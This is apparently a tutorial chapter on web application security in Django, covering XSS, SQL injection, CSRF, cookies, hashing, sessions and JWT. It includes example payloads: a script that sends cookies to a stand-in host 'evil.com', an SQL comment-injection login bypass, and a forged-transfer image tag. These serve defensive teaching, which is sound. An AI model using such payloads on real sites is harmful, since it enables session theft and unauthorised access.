# Web App Security

![Bidur Sapkota](https://www.bidursapkota.com.np/images/gravatar.webp "Bidur Sapkota - Developer")&nbsp;[Bidur Sapkota](https://www.bidursapkota.com.np/)

![Web Application Security by Bidur Sapkota](/images/unit-5/16-web-app-security-1200.webp "Web Application Security – Blog by Bidur Sapkota")

## Table of Contents

1. [5.1 Common Vulnerabilities](#51-common-vulnerabilities)
   - [5.1.1 Cross-Site Scripting (XSS)](#511-cross-site-scripting-xss)
   - [5.1.2 SQL Injection](#512-sql-injection)
   - [5.1.3 Cross-Site Request Forgery (CSRF)](#513-cross-site-request-forgery-csrf)
2. [5.2 Security Best Practices](#52-security-best-practices)
   - [5.2.1 Input Validation](#521-input-validation)
   - [5.2.2 Input Sanitization](#522-input-sanitisation)
   - [5.2.3 HTTPS (HTTP Secure)](#523-https-http-secure)
   - [5.2.4 Secure Cookies](#524-secure-cookies)
   - [5.2.5 Environment Variables](#525-environment-variables)
3. [5.3 Authentication](#53-authentication)
   - [5.3.1 Password Security](#531-password-security)
   - [5.3.2 Session-Based Authentication](#532-session-based-authentication)
   - [5.3.3 Token-Based Authentication](#533-token-based-authentication)
   - [5.3.4 JSON Web Tokens (JWT)](#534-json-web-tokens-jwt)
   - [5.3.5 Refresh Tokens](#535-refresh-tokens)
4. [5.4 Security in Full-Stack Apps](#54-security-in-full-stack-apps)
   - [5.4.1 Same-Origin Policy (SOP)](#541-same-origin-policy-sop)
   - [5.4.2 Cross-Origin Resource Sharing (CORS)](#542-cross-origin-resource-sharing-cors)
   - [5.4.3 Session Hardening](#543-session-hardening)
   - [5.4.4 Browser Security Headers](#544-browser-security-headers)
5. [Questions](#questions)

Web application security is the practice of protecting websites and web applications from unauthorised access, data breaches, and malicious attacks. As web applications handle sensitive user data, financial transactions, and critical business operations, security is a fundamental requirement rather than an optional feature. Security vulnerabilities can lead to data theft, financial losses, reputation damage, legal consequences, and loss of user trust. Understanding common vulnerabilities and implementing security best practices is essential for every web developer.

---

## 5.1 Common Vulnerabilities

Web applications face numerous security threats. The three most common and dangerous vulnerabilities are Cross-Site Scripting (XSS), SQL Injection, and Cross-Site Request Forgery (CSRF). These vulnerabilities have been consistently listed in the OWASP (Open Web Application Security Project) Top 10 security risks for many years.

### 5.1.1 Cross-Site Scripting (XSS)

Cross-Site Scripting (XSS) is a security vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. When a user visits an infected page, the malicious script executes in their browser with the same privileges as legitimate scripts from the trusted website. The term "Cross-Site" refers to the ability of the attack to cross the boundaries between websites. Browsers cannot distinguish between legitimate scripts and injected ones; when a browser receives HTML content containing JavaScript, it executes all scripts without questioning their origin.

The attack typically follows this pattern: the attacker identifies a vulnerability where user input is displayed without proper sanitisation; the attacker crafts a malicious payload containing JavaScript code; the payload is delivered to victims through URLs, forms, or stored content; the victim's browser executes the malicious script; and the script can steal cookies, modify page content, redirect users, or perform actions on behalf of the user.

**Types of XSS attacks**

- **Stored XSS (Persistent XSS):** The most dangerous type—the malicious script is permanently stored on the target server, typically in a database. Every user who views the infected content becomes a victim. Common locations include comment sections, user profiles, product reviews, and message boards. For example, if an attacker posts a comment containing `<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>`, every user viewing that comment would have their session cookies stolen.
- **Reflected XSS (Non-Persistent XSS):** The malicious input is immediately reflected back to the user without being stored. The attack is typically delivered through phishing emails or malicious links. The attacker crafts a URL containing the malicious script as a parameter; when a victim clicks the link, the server includes the parameter value in the response and the browser executes the script.
- **DOM-Based XSS:** A client-side attack where the vulnerability exists in the JavaScript code rather than the server-side code. The malicious payload never reaches the server; it is processed entirely by client-side JavaScript. This occurs when JavaScript reads data from an attacker-controllable source (like the URL) and passes it to a dangerous function (like `innerHTML` or `document.write`).

**Impact of XSS attacks**

XSS attacks can have severe consequences: session hijacking (stealing session cookies to impersonate victims), credential theft (injecting fake login forms), keylogging (capturing all keystrokes on the page), phishing (modifying page content to display false information), malware distribution (redirecting users to malicious websites), website defacement, and extraction of sensitive information displayed on the page.

**Django's built-in XSS protection**

Django provides automatic protection against XSS through its template engine. By default, Django's template system automatically escapes HTML special characters in variables: `<` becomes `&lt;`, `>` becomes `&gt;`, `'` becomes `&#x27;`, `"` becomes `&quot;`, and `&` becomes `&amp;`.

```python
# views.py
from django.shortcuts import render

def display_comment(request):
    # Imagine this comment came from user input or database
    user_comment = "<script>alert('XSS Attack!')</script>"
    return render(request, 'comment.html', {'comment': user_comment})
```

```html
<!-- comment.html -->
<!-- SAFE: Django auto-escapes by default -->
<p>Comment: {{ comment }}</p>
<!-- Renders as: <p>Comment: &lt;script&gt;alert('XSS Attack!')&lt;/script&gt;</p> -->

<!-- DANGEROUS: Never use |safe with untrusted data -->
<p>Comment: {{ comment|safe }}</p>
<!-- Would execute the JavaScript! -->
```

_Listing 5.1: Safe versus unsafe rendering in Django templates. The default auto-escaping neutralises injected scripts; the `|safe` filter bypasses this protection and should never be applied to untrusted data._

### 5.1.2 SQL Injection

SQL Injection is a code injection technique that exploits vulnerabilities in applications that construct SQL queries using user input. It allows attackers to interfere with the queries that an application makes to its database. Despite being well-understood, SQL Injection continues to affect applications due to improper coding practices.

**How SQL Injection works**

SQL Injection occurs when user-supplied data is included in SQL queries without proper validation or escaping. The attacker provides input that changes the structure and meaning of the SQL statement. Consider a simple login query:

```sql
SELECT * FROM users WHERE username = 'user_input' AND password = 'password_input'
```

If an attacker enters `admin' -- ` as the username, the query becomes:

```sql
SELECT * FROM users WHERE username = 'admin' -- ' AND password = 'password_input'
```

> The `--` is a SQL comment that ignores everything after it. The query now only checks for the username "admin" and completely bypasses the password check.

_Listing 5.2: SQL Injection attack via comment injection. The attacker-supplied `--` turns the password check into a comment, granting unauthorised access._

**Types of SQL Injection**

- **In-band SQL Injection:** The most common type, where the attacker uses the same communication channel to launch the attack and gather results. Includes _error-based_ injection (triggering database errors that reveal structural information) and _union-based_ injection (using the `UNION` operator to combine results from injected queries with legitimate ones).
- **Blind SQL Injection:** Used when the application does not show database errors or query results. Includes _boolean-based_ injection (sending queries that return true or false, observing response changes) and _time-based_ injection (sending queries that cause delays, measuring response times to infer information).
- **Out-of-band SQL Injection:** Used when in-band techniques fail. The attacker uses database features to make outbound connections (DNS or HTTP requests) to extract data.

**Impact of SQL Injection**

SQL Injection can lead to unauthorised data access (reading sensitive data), data modification (inserting, updating, or deleting records), data deletion (dropping entire tables or databases), authentication bypass (circumventing login mechanisms), privilege escalation (gaining administrative database rights), remote code execution (on some database servers), and complete system compromise (database servers often have access to internal networks).

**Django's protection against SQL Injection**

Django's ORM (Object-Relational Mapper) provides strong protection against SQL Injection by automatically escaping and safely parameterising user input.

```python
# views.py
from django.shortcuts import render
from .models import User

def search_user(request):
    username = request.GET.get('username', '')

    # SAFE: Using Django ORM (parameterized query)
    users = User.objects.filter(username=username)

    return render(request, 'results.html', {'users': users})
```

_Listing 5.3: Safe query using Django's ORM, which generates parameterised SQL internally._

Django translates the ORM query to a parameterised SQL query, ensuring that user input cannot alter the query structure. Raw SQL queries with string concatenation must never be used:

```python
# DANGEROUS - Never do this!
query = f"SELECT * FROM users WHERE username = '{username}'"

# SAFE - If raw SQL is necessary, use parameterized queries
from django.db import connection
with connection.cursor() as cursor:
    cursor.execute("SELECT * FROM users WHERE username = %s", [username])
```

_Listing 5.4: Dangerous string-concatenated query versus safe parameterised query. Django uses `%s` as the placeholder and translates it to the correct format for each database driver (`$1` for PostgreSQL, `?` for MySQL)._

Under the hood, when Django ORM executes `User.objects.filter(username=username)`, it generates a prepared statement similar to `SELECT * FROM users WHERE username = %s` and passes the value separately to the database driver, preventing injected SQL from being interpreted as code.

### 5.1.3 Cross-Site Request Forgery (CSRF)

Cross-Site Request Forgery (CSRF), also known as "session riding" or "one-click attack," is an attack that forces authenticated users to submit unwanted requests to a web application. Unlike XSS, which exploits the trust a user has in a website, CSRF exploits the trust that a website has in a user's browser. CSRF attacks target state-changing requests (such as transferring funds or changing passwords) rather than data theft, since the attacker cannot see the response.

**How CSRF works**

When a user logs into a website, the browser stores authentication cookies that are automatically sent with every request to that website—including requests initiated by other websites. A CSRF attack proceeds as follows: the victim is authenticated on the target website (e.g., their bank); the victim visits a malicious website while still logged in; the malicious website contains code that makes a request to the target website; the browser automatically includes the victim's authentication cookies; and the target website processes the request as if it came from the legitimate user.

For example, a malicious website might contain:

```html
<img src="https://bank.com/transfer?to=attacker&amount=10000" />
```

When the victim loads this page, the browser attempts to load the "image" and makes a GET request to the bank with the victim's cookies.

_Listing 5.5: A CSRF attack using an image tag. The browser's automatic cookie inclusion causes the transfer request to appear legitimate._

CSRF attacks are particularly dangerous because of silent execution (the attack happens without the user's knowledge), legitimate credentials (the request uses the victim's actual authentication), difficult detection (requests appear to come from legitimate users), wide attack surface (any state-changing action is potentially vulnerable), and no required user interaction beyond loading a page.

**Common CSRF attack scenarios** include form-based attacks (hidden forms on malicious websites that auto-submit), image tag attacks (using image tags to make GET requests), AJAX attacks (using JavaScript to send cross-origin requests, limited by CORS), and clickjacking (hiding malicious actions behind legitimate-looking elements).

**Django's CSRF protection**

Django provides built-in CSRF protection that is enabled by default, using a token-based approach. When rendering a form, Django generates a unique CSRF token; this token is included in the form as a hidden field; when the form is submitted, Django verifies the token; if the token is missing or invalid, the request is rejected. Since the attacker cannot access the CSRF token (due to the same-origin policy), they cannot forge valid requests.

```python
# views.py
from django.shortcuts import render, redirect

def transfer_money(request):
    if request.method == 'POST':
        # The request already passed CSRF validation (Django handles this)
        recipient = request.POST.get('recipient')
        amount = request.POST.get('amount')
        # Process the transfer...
        return redirect('success')
    return render(request, 'transfer.html')
```

```html
<!-- transfer.html -->
<form method="POST">
  {% csrf_token %}
  <!-- This adds the hidden CSRF token field -->
  <input type="text" name="recipient" placeholder="Recipient" />
  <input type="number" name="amount" placeholder="Amount" />
  <button type="submit">Transfer</button>
</form>
```

_Listing 5.6: CSRF protection in Django. The `{% csrf_token %}` template tag generates a hidden input field containing the token, which Django verifies on submission._

---

## 5.2 Security Best Practices

Implementing security is not about adding a single feature but about adopting a security-first mindset throughout the development process. This section covers essential security practices that every web developer should follow.

### 5.2.1 Input Validation

Input validation is the process of ensuring that user-supplied data meets expected criteria before processing it. It acts as the first line of defence against malicious input. The principle is simple: never trust user input. Every piece of data that enters the application from external sources—form submissions, URL parameters, HTTP headers, cookies, file uploads, API requests, and data from third-party services—is potentially dangerous.

**Validation approaches**

- **Whitelist validation (allowlist):** Defines what is acceptable and rejects everything else. This is the preferred approach because it is more secure. For example, if a field should only contain letters, accept a–z and A–Z and reject everything else.
- **Blacklist validation (denylist):** Defines what is not acceptable. This approach is weaker because attackers often find ways to bypass blacklists. For example, blocking `<script>` might be bypassed with `<SCRIPT>` or `<scr<script>ipt>`.

**Validation rules**

Effective input validation should check data type (is the input the expected type?), length (within acceptable limits?), format (matches the expected pattern?), range (for numbers, within acceptable bounds?), character set (only allowed characters?), and business logic (does the input make sense in context?).

**Client-side versus server-side validation**

Client-side validation occurs in the user's browser before data is sent to the server. It provides immediate feedback and reduces unnecessary server requests, but is easily bypassed (by disabling JavaScript, modifying code, or sending requests directly to the server). Client-side validation should only be used for user experience, never for security. Server-side validation is mandatory for security. All data must be validated on the server, regardless of any client-side validation.

```python
# forms.py
from django import forms

class ContactForm(forms.Form):
    name = forms.CharField(max_length=100)
    email = forms.EmailField()
    age = forms.IntegerField(min_value=1, max_value=120)
    message = forms.CharField(max_length=1000)
```

```python
# views.py
from django.shortcuts import render
from .forms import ContactForm

def contact(request):
    if request.method == 'POST':
        form = ContactForm(request.POST)
        if form.is_valid():
            # Data is validated and safe to use
            name = form.cleaned_data['name']
            email = form.cleaned_data['email']
            # Process the data...
            return render(request, 'success.html')
    else:
        form = ContactForm()
    return render(request, 'contact.html', {'form': form})
```

_Listing 5.7: Django form validation. The form class defines validation constraints; `is_valid()` checks all rules; `cleaned_data` provides the validated, safe values._

### 5.2.2 Input Sanitisation

Input sanitisation is the process of cleaning or transforming user input to remove or neutralise potentially harmful content. While validation accepts or rejects input, sanitisation modifies it to make it safe. Sanitisation is appropriate when accepting rich content (like HTML) from users, when complete rejection is not practical, or when cleaning data before storage or display. Sanitisation should complement validation, not replace it.

**Sanitisation techniques**

- **HTML encoding/escaping:** The most common form of sanitisation, where special characters are converted to their HTML entity equivalents (`<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`, `'` → `&#x27;`). This prevents HTML tags from being interpreted as markup.
- **HTML sanitisation libraries:** When some HTML must be allowed (e.g., in a WYSIWYG editor), sanitisation libraries remove dangerous tags and attributes while preserving safe ones. Popular Python libraries include _bleach_ (allows whitelisting specific tags and attributes) and _html-sanitizer_ (cleans HTML while preserving structure).
- **SQL parameter escaping:** Special characters in user input are escaped so they are treated as literal values, not SQL syntax. Django's ORM handles this automatically.
- **URL encoding:** Special characters in URLs are encoded using percent-encoding (e.g., space becomes `%20`).

### 5.2.3 HTTPS (HTTP Secure)

HTTPS (Hypertext Transfer Protocol Secure) is the secure version of HTTP, using encryption to protect communication between the user's browser and the web server. HTTPS uses TLS (Transport Layer Security), the successor to SSL (Secure Sockets Layer), as the current encryption standard.

**Security properties of HTTPS**

HTTPS provides three key security properties. _Encryption_ ensures all data transmitted between the browser and server is encrypted; even if an attacker intercepts the traffic, they cannot read the content. _Data integrity_ ensures that data cannot be modified during transmission without detection; any tampering is detected, preventing man-in-the-middle attacks. _Authentication_ verifies that the server is who it claims to be through digital certificates issued by trusted Certificate Authorities (CAs), preventing attackers from impersonating legitimate websites.

**The HTTPS handshake process**

When a browser connects to an HTTPS website:  
(1) the browser sends supported encryption methods to the server (Client Hello)  
(2) the server responds with the chosen encryption method and its certificate (Server Hello)  
(3) the browser verifies the certificate with the CA  
(4) a shared secret key is established using asymmetric encryption (Key Exchange)  
(5) all subsequent data is encrypted with the shared key.

**Why HTTPS is essential**

HTTPS protects against eavesdropping on public WiFi and compromised networks, prevents man-in-the-middle attacks, provides SEO benefits (Google uses HTTPS as a ranking signal), displays browser trust indicators (padlock icons), is required for modern web features (service workers, geolocation, camera/microphone access, HTTP/2), and is mandatory for legal and regulatory compliance (GDPR, PCI-DSS).

**Implementing HTTPS**

Certificates can be obtained from Let's Encrypt (free, automated), commercial CAs (paid, with additional features), or cloud providers (managed certificates from AWS, Azure, GCP).

```python
# settings.py

# Redirect all HTTP requests to HTTPS
SECURE_SSL_REDIRECT = True

# Ensure cookies are only sent over HTTPS
SESSION_COOKIE_SECURE = True
CSRF_COOKIE_SECURE = True

# Enable HSTS (HTTP Strict Transport Security)
SECURE_HSTS_SECONDS = 31536000  # 1 year
SECURE_HSTS_INCLUDE_SUBDOMAINS = True
SECURE_HSTS_PRELOAD = True
```

_Listing 5.8: Django HTTPS configuration. `SECURE_SSL_REDIRECT` forces HTTPS; HSTS tells browsers to only communicate via HTTPS, preventing SSL stripping attacks and eliminating insecure redirects._

### 5.2.4 Secure Cookies

Cookies are small pieces of data stored by the browser and sent with every request to the website that created them. They are essential for maintaining user sessions, remembering preferences, and tracking behaviour. Because cookies often contain sensitive information (such as session identifiers), securing them is crucial.

**Cookie security attributes**

- **Secure flag:** Ensures cookies are only sent over HTTPS connections. Without this flag, cookies can be transmitted over unencrypted HTTP, making them vulnerable to interception.
- **HttpOnly flag:** Prevents JavaScript from accessing the cookie, protecting against XSS attacks where malicious scripts might try to steal session cookies using `document.cookie`. Cookies with this flag cannot be read or modified by JavaScript but are still sent with HTTP requests automatically.
- **SameSite attribute:** Controls when cookies are sent with cross-site requests, providing protection against CSRF attacks. `Strict` sends cookies only with same-site requests; `Lax` (the default in modern browsers) sends cookies with same-site requests and top-level navigations from external sites; `None` sends cookies with all requests but requires the Secure flag.
- **Domain attribute:** Specifies which domains can receive the cookie, preventing cookies from being sent to unintended subdomains.
- **Path attribute:** Limits which paths can access the cookie, preventing cookies from being sent to parts of the application that do not need them.
- **Expires/Max-Age attributes:** Control how long the cookie persists. Session cookies (no expiration set) are deleted when the browser closes; persistent cookies (with an expiration date) are stored on disk. For sensitive session cookies, prefer session cookies or short expiration times.

```python
# settings.py

# Session cookie settings
SESSION_COOKIE_SECURE = True      # Only send over HTTPS
SESSION_COOKIE_HTTPONLY = True    # Not accessible to JavaScript
SESSION_COOKIE_SAMESITE = 'Lax'   # CSRF protection
SESSION_COOKIE_AGE = 1209600      # 2 weeks in seconds

# CSRF cookie settings
CSRF_COOKIE_SECURE = True         # Only send over HTTPS
CSRF_COOKIE_HTTPONLY = True       # Not accessible to JavaScript
CSRF_COOKIE_SAMESITE = 'Lax'      # CSRF protection
```

_Listing 5.9: Django secure cookie configuration._

**Session security best practices** include regenerating the session ID after login (to prevent session fixation attacks), setting appropriate session timeout values, implementing session invalidation on logout, and considering server-side session storage (database or cache) rather than cookies.

### 5.2.5 Environment Variables

Environment variables are key-value pairs that exist in the operating system's environment, used to configure applications without hardcoding values in source code. For web applications, they are essential for managing configuration that varies between environments and for storing sensitive information.

**Why environment variables are important**

Sensitive information like API keys, database passwords, and secret keys should never be stored in source code, which is often stored in version control, shared among team members, and uploaded to code hosting platforms. Environment variables keep secrets out of the codebase. They enable environment separation (development, staging, and production can use different configurations with the same code), portability (applications deploy to different servers without code changes), and align with the Twelve-Factor App methodology, a widely accepted best practice for modern web applications.

**What should be stored in environment variables:** secret keys (Django's `SECRET_KEY`, encryption keys), database credentials, API keys, debug flags, allowed hosts, email configuration, cloud service credentials, and feature flags.

```bash
# .env file (add to .gitignore!)
DJANGO_SECRET_KEY=your-secret-key-here
DJANGO_DEBUG=True
DB_NAME=mydb
DB_USER=myuser
DB_PASSWORD=mypassword
DB_HOST=localhost
ALLOWED_HOSTS=localhost,127.0.0.1
```

```python
# settings.py
from dotenv import load_dotenv
import os

# Load environment variables from .env file
load_dotenv()

SECRET_KEY = os.environ.get('DJANGO_SECRET_KEY')

DEBUG = os.environ.get('DJANGO_DEBUG', 'False') == 'True'
# ... rest of settings
```

_Listing 5.10: Using environment variables with `python-dotenv` in Django. The `.env` file must be added to `.gitignore` and never committed to version control._

---

## 5.3 Authentication

Authentication is the process of verifying the identity of a user, device, or system. It answers the question: "Who are you?" In web applications, authentication is the foundation of security, determining who can access the system and what actions they can perform.

**Authentication versus authorisation**

Authentication (AuthN) verifies identity—confirming that users are who they claim to be. Common authentication factors include _something you know_ (passwords, PINs, security questions), _something you have_ (security tokens, smartphones, smart cards), and _something you are_ (fingerprints, facial recognition, retina scans). Authorisation (AuthZ) determines access—after authentication, it decides what the authenticated user is permitted to do. The flow proceeds as: user provides credentials → system verifies credentials (authentication) → user is granted an identity → system checks permissions for requested actions (authorisation) → access is granted or denied.

### 5.3.1 Password Security

Passwords are the most common form of authentication. Users trust that their passwords are protected. If passwords are compromised, attackers can access user accounts, steal personal information, perform unauthorised transactions, and access other services if passwords are reused. Password breaches have affected billions of accounts, making proper password handling a fundamental responsibility of every developer.

**Never store passwords in plain text**

Storing passwords in plain text is one of the most dangerous security mistakes. If the database is compromised, all passwords are immediately exposed. Database breaches expose all passwords instantly; database administrators can see all passwords; backup files contain readable passwords; and log files might accidentally capture passwords. The rule is: never store passwords in a recoverable form.

**Password hashing**

Password hashing is a one-way cryptographic function that transforms a password into a fixed-length string. Its key properties are: _one-way function_ (irreversible—given a hash, it is computationally infeasible to recover the original password, unlike encryption which is designed to be reversible); _deterministic_ (the same input always produces the same output, enabling verification by comparing hashes); _collision resistance_ (extremely difficult to find two different inputs that produce the same hash); and _avalanche effect_ (a small change in input produces a drastically different hash—"password1" and "password2" yield completely different hashes).

**Why simple hashing is not enough**

Basic hash functions like MD5 or SHA-1 are unsuitable for password hashing. Their speed is a vulnerability: modern GPUs can compute billions of MD5 hashes per second, enabling rapid brute-force attacks. Rainbow table attacks use precomputed hashes for common passwords; if attackers obtain a hash, they simply look it up. Additionally, identical passwords produce identical hashes, revealing this information to attackers.

**Salting**

A salt is a random value added to the password before hashing. Each user has a unique salt stored alongside their password hash. The process is: generate a random salt → combine the salt with the password → hash the combined value → store both the salt and the hash. Salting renders rainbow tables useless (separate tables would be needed for each salt), ensures identical passwords produce different hashes, and increases the computational cost of attacks.

**Modern password hashing algorithms**

Modern password hashing algorithms are specifically designed to be slow and memory-intensive, making brute-force attacks impractical:

_Table 5.1: Modern password hashing algorithms._

| Algorithm | Description                                                                                                                                                                                                     |
| :-------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| bcrypt    | Designed in 1999; incorporates a salt automatically and has a configurable work factor (cost) that can be increased as hardware improves                                                                        |
| Argon2    | Winner of the Password Hashing Competition (2015); resists both GPU-based and side-channel attacks; three variants: Argon2d (GPU resistance), Argon2i (side-channel resistance), Argon2id (hybrid, recommended) |
| PBKDF2    | Applies a hash function many times with a salt; Django uses PBKDF2 with SHA256 by default                                                                                                                       |
| scrypt    | Designed to be memory-hard, making hardware-based attacks expensive                                                                                                                                             |

**Django's password handling**

Django provides robust password hashing out of the box, using PBKDF2 with SHA256 and a configurable number of iterations by default.

```python
# Django handles password hashing automatically when using User model
from django.contrib.auth.models import User

# Creating a user - password is automatically hashed
user = User.objects.create_user(
    username='john',
    email='john@example.com',
    password='secretpassword'  # This gets hashed automatically
)

# Verifying a password
if user.check_password('secretpassword'):
    print("Password is correct")
```

_Listing 5.11: Django's automatic password hashing. Passwords are stored in the format `algorithm$iterations$salt$hash` (e.g., `pbkdf2_sha256$390000$randomsalt$hashedvalue`)._

**Password policies and best practices**

Require passwords of at least 8–12 characters (longer passwords are exponentially harder to crack). Consider requiring a mix of uppercase and lowercase letters, numbers, and special characters, though overly complex requirements can lead to predictable patterns. Reject commonly used passwords (Django includes a built-in validator). Avoid password hints (they often reveal too much information). Implement account lockout after multiple failed attempts (but avoid permanent lockouts, which can be abused for denial of service). Secure password reset mechanisms must use time-limited tokens, send reset links via verified email, invalidate tokens after use, and not reveal whether an email exists in the system.

### 5.3.2 Session-Based Authentication

A session is a period of interaction between a user and a web application. Since HTTP is stateless (each request is independent), sessions provide a mechanism to maintain state across multiple requests. Session-based authentication works as follows: the user submits login credentials; the server verifies credentials and creates a session; the server sends a session ID to the browser (usually in a cookie); the browser includes the session ID in subsequent requests; and the server uses the session ID to identify the user.

**Session creation and storage**

When a user logs in successfully, the server generates a unique, unpredictable session ID, creates a session record, stores user information in the session, and sends the session ID to the browser. Session data can be stored in various locations: server memory (fast but limited, lost on restart, does not work with multiple servers), database (persistent and scalable, slightly slower), cache such as Redis or Memcached (fast and scalable, good for distributed systems), or files (simple but slow, unsuitable for high-traffic sites).

**Session security concerns**

- **Session hijacking:** Attackers steal the session ID through network sniffing (prevented by HTTPS), XSS attacks (prevented by HttpOnly cookies), or man-in-the-middle attacks (prevented by HTTPS and HSTS).
- **Session fixation:** Attackers set a known session ID before the user logs in, then use the same session ID after login. Prevention: regenerate the session ID after successful login.
- **Session prediction:** Attackers try to guess valid session IDs. Prevention: use cryptographically random, long session IDs.

**Session management best practices:** use HTTPS for all authenticated sessions; set secure cookie attributes (Secure, HttpOnly, SameSite); regenerate the session ID after login; implement session timeout (idle and absolute); provide logout functionality that destroys the session; and consider binding sessions to IP address or user agent (with caution).

```python
# settings.py

# Session engine options
SESSION_ENGINE = 'django.contrib.sessions.backends.db'  # Database (default)
# SESSION_ENGINE = 'django.contrib.sessions.backends.cache'  # Cache
# SESSION_ENGINE = 'django.contrib.sessions.backends.cached_db'  # Cache + DB

# Session cookie settings
SESSION_COOKIE_AGE = 1209600  # 2 weeks in seconds
SESSION_COOKIE_SECURE = True  # HTTPS only
SESSION_COOKIE_HTTPONLY = True  # No JavaScript access
SESSION_COOKIE_SAMESITE = 'Lax'  # CSRF protection

# Session expiry
SESSION_EXPIRE_AT_BROWSER_CLOSE = False  # Persistent sessions
SESSION_SAVE_EVERY_REQUEST = True  # Update session on each request
```

_Listing 5.12: Django session configuration._

### 5.3.3 Token-Based Authentication

Session-based authentication works well for traditional web applications but has limitations. Sessions require server-side storage, creating scalability challenges in distributed systems where session data must be shared across servers. Cookies are domain-specific, so sessions do not work well for APIs serving multiple domains or mobile applications. RESTful APIs should be stateless, but session-based authentication introduces state on the server. Token-based authentication addresses these issues by storing authentication information in the token itself.

**How token-based authentication works**

The user submits login credentials; the server verifies credentials; the server generates a token containing user information; the token is sent to the client; the client stores the token (in localStorage, sessionStorage, or memory); the client includes the token in the `Authorization` header of subsequent requests; and the server validates the token and extracts user information.

**Advantages of token-based authentication**

Token-based authentication is _stateless_ (the server does not need to store session data; all necessary information is in the token, making horizontal scaling straightforward), _cross-domain friendly_ (tokens can be sent to any domain, suitable for microservices architectures and single-page applications), _mobile-friendly_ (tokens work well with mobile applications that lack cookie support), and _decoupled_ (the authentication server can be separate from the application server, enabling Single Sign-On implementations).

### 5.3.4 JSON Web Tokens (JWT)

JSON Web Token (JWT, pronounced "jot") is an open standard (RFC 7519) for securely transmitting information between parties as a JSON object. JWTs are self-contained tokens that include all necessary information about the user, eliminating the need for database lookups during request validation.

**JWT structure**

A JWT consists of three parts separated by dots: `header.payload.signature`.

The _header_ typically contains the signing algorithm (`alg`, e.g., HS256, RS256) and the token type (`typ`, JWT), Base64Url-encoded to form the first part:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

The _payload_ contains claims—statements about the user and additional metadata. Registered claims include `iss` (issuer), `sub` (subject, usually user ID), `aud` (audience), `exp` (expiration as Unix timestamp), `nbf` (not before), `iat` (issued at), and `jti` (unique token ID). Public claims are custom claims agreed upon by parties; private claims are application-specific.

```json
{
  "sub": "1234567890",
  "name": "John Doe",
  "admin": true,
  "iat": 1516239022,
  "exp": 1516242622
}
```

The _signature_ ensures the token has not been tampered with. It is created by encoding the header, encoding the payload, combining them with a dot, and signing with the specified algorithm:

```js
HMACSHA256(base64UrlEncode(header) + "." + base64UrlEncode(payload), secret);
```

If anyone modifies the header or payload, signature verification will fail.

_Listing 5.13: JWT structure. The header specifies the algorithm, the payload carries claims, and the signature provides integrity verification._

**JWT signing algorithms**

- **Symmetric algorithms (HMAC):** HS256, HS384, HS512 use the same secret key for signing and verification. Simpler and faster, but the secret must be shared between services. Suitable when the same service issues and verifies tokens.
- **Asymmetric algorithms (RSA, ECDSA):** RS256, RS384, RS512, ES256 use a private key for signing and a public key for verification. Only the issuer needs the private key; anyone can verify with the public key. Suitable for distributed systems and third-party token verification.

**JWT authentication flow**

The client sends credentials to the authentication endpoint; the server validates credentials; the server creates a JWT with user claims and signs it; the server returns the JWT; the client stores the token; the client includes the token in the `Authorization` header (`Bearer <token>`); the server verifies the signature and checks claims; and the server processes the request if the token is valid.

**JWT security considerations**

- **Token expiration:** Always set an expiration time (`exp` claim). Short-lived tokens are more secure: access tokens typically last 15 minutes to 1 hour; refresh tokens last days to weeks.
- **Token storage:** Each client-side storage option has trade-offs:

_Table 5.2: JWT storage options._

| Storage         | XSS Vulnerable | CSRF Vulnerable | Notes                                |
| :-------------- | :------------- | :-------------- | :----------------------------------- |
| localStorage    | Yes            | No              | Persistent, accessible to JavaScript |
| sessionStorage  | Yes            | No              | Cleared when tab closes              |
| Memory          | Yes            | No              | Most secure, cleared on refresh      |
| HttpOnly Cookie | No             | Yes             | Requires CSRF protection             |

- **Sensitive information:** JWT payloads are Base64-encoded, not encrypted. Anyone can decode and read the payload. Never include passwords, credit card numbers, or sensitive personal information.
- **Token revocation:** JWTs are self-contained, making revocation challenging. Strategies include short expiration times, token blacklists (which require storage), and refresh token rotation.
- **Algorithm confusion attacks:** Always specify and validate the expected algorithm. Never trust the algorithm specified in the token header without verification. Reject the "none" algorithm.

**JWT in Django (using djangorestframework-simplejwt)**

```python
# settings.py
INSTALLED_APPS = [
    # ...
    'rest_framework',
    'rest_framework_simplejwt',
]

REST_FRAMEWORK = {
    'DEFAULT_AUTHENTICATION_CLASSES': (
        'rest_framework_simplejwt.authentication.JWTAuthentication',
    ),
}

from datetime import timedelta

SIMPLE_JWT = {
    'ACCESS_TOKEN_LIFETIME': timedelta(minutes=30),
    'REFRESH_TOKEN_LIFETIME': timedelta(days=7),
    'ROTATE_REFRESH_TOKENS': True,  # New refresh token on each use
    'ALGORITHM': 'HS256',
}
```

```python
# urls.py
from rest_framework_simplejwt.views import (
    TokenObtainPairView,
    TokenRefreshView,
)

urlpatterns = [
    path('api/token/', TokenObtainPairView.as_view(), name='token_obtain_pair'),
    path('api/token/refresh/', TokenRefreshView.as_view(), name='token_refresh'),
]
```

_Listing 5.14: JWT configuration in Django using `djangorestframework-simplejwt`._

### 5.3.5 Refresh Tokens

If access tokens have long expiration times, stolen tokens remain valid for an extended period, increasing security risk. If access tokens have short expiration times, users must log in frequently, degrading user experience. Refresh tokens solve this dilemma.

**How refresh tokens work**

The access token is short-lived (minutes) and used for API requests. The refresh token is long-lived (days or weeks) and used only to obtain new access tokens. The flow proceeds as: the user logs in and receives both tokens; the user makes API requests with the access token; the access token expires; the client uses the refresh token to obtain a new access token; and if the refresh token is also expired, the user must log in again.

**Refresh token security**

Refresh tokens are high-value targets. Security measures include storing refresh tokens securely (HttpOnly cookies if possible), implementing refresh token rotation (issuing a new refresh token on each use), maintaining a list of valid refresh tokens, detecting and preventing refresh token reuse (a potential theft indicator), and allowing users to revoke all refresh tokens (logout from all devices).

---

## 5.4 Security in Full-Stack Apps

Modern full-stack applications often involve frontend and backend running on different origins. This architecture introduces security considerations around cross-origin communication and session management.

### 5.4.1 Same-Origin Policy (SOP)

The Same-Origin Policy is a fundamental browser security mechanism that restricts how documents or scripts from one origin can interact with resources from another origin. Two URLs have the same origin if they share the same protocol, host, and port.

_Table 5.3: Same-origin examples._

| URL A                | URL B                   | Same Origin? | Reason                    |
| :------------------- | :---------------------- | :----------- | :------------------------ |
